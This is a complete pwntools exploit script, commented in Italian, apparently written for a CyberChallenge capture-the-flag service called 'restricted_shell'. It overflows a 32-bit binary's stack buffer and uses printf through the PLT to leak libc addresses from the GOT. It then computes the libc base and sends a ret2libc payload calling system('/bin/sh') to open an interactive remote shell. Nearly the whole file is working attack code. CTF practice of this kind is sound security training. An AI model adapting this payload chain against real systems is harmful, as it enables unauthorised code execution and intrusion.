#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template restricted_shell
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'restricted_shell')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX unknown - GNU_STACK missing
# PIE:        No PIE (0x8048000)
# Stack:      Executable
# RWX:        Has RWX segments
# Stripped:   No

offset = 44

main_addr = exe.sym['shell']

printf_plt = exe.plt['printf']
printf_got = exe.got['printf']

gets_plt = exe.plt['gets']
gets_got = exe.got['gets']


payload_printf = flat(
    b"A" * offset,
    p32(printf_plt),   # 1. Salta a printf
    p32(main_addr),    # 2. Dopo printf, torna al main!
    p32(printf_got)    # 3. Argomento: stampa cosa c'è dentro la GOT di printf
)

payload_gets = flat(
    b"A" * offset,
    p32(printf_plt),   # 1. Salta a printf
    p32(main_addr),    # 2. Dopo printf, torna al main!
    p32(gets_got)    # 3. Argomento: stampa cosa c'è dentro la GOT di gets
)




# io = start()

io = remote("shell.challs.cyberchallenge.it", 9123)

io.sendlineafter(b"> ", payload_printf)

io.recvuntil(b"Try: sudo apt install <")
io.recvline() # Le AAAA del payload
io.recvline() # Riga vuota

leak_printf_raw = io.recv(4)

printf_leak = u32(leak_printf_raw)

print("Printf leak: " + hex(printf_leak))



io.sendlineafter(b"> ", payload_gets)

io.recvuntil(b"Try: sudo apt install <")
io.recvline() # Le AAAA del payload
io.recvline() # Riga vuota

leak_gets_raw = io.recv(4)

gets_leak = u32(leak_gets_raw)

print("gets leak: " + hex(gets_leak))

# Ho scoperto che sta usando "libc6-i386_2.27-3ubuntu1_amd64" dal database delle libc
# Mi trovo l'indirizzo di base della libc:

printf_offset = 0x050b60 # Trovato sul db della specifica libc
libc_base = printf_leak - printf_offset

system_offset = 0x03cd10
system_add = libc_base + system_offset

binsh_offset = 0x17b8cf
binsh_add = libc_base + binsh_offset


payload = flat(
    b"A" * offset,
    p32(system_add),
    0x0,
    p32(binsh_add)
)

io.sendlineafter(b"> ", payload)

io.interactive()

